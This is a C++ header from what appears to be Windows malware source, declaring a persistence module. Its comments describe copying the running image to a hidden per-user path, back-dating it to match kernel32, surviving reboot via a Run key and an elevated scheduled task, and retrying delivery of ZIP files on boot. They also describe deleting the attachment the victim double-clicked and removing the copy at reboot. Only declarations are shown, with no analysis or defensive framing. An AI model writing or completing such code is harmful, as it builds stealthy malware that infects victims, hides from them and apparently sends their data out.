#pragma once
#include "common.h"

namespace vsp::persist {

// Copies the running image into the per-user install path, hides it, and
// back-dates it to match kernel32. Returns the destination, or empty on failure.
std::wstring install_copy();

// Survives logoff/reboot. Run key is unconditional; the scheduled task is only
// attempted when elevated, since it needs TASK_RUNLEVEL_HIGHEST.
bool add_run_key(const std::wstring& target);
bool add_task(const std::wstring& target);

// A ZIP that could not be delivered. Retried on the next boot via RunOnce.
bool record_pending(const std::wstring& zip_path);
std::wstring take_pending();
void clear_pending();

// Removes the attachment the user double-clicked, at next reboot.
void cleanup_original();

// Removes the installed copy at next reboot.
void self_delete();

} // namespace vsp::persist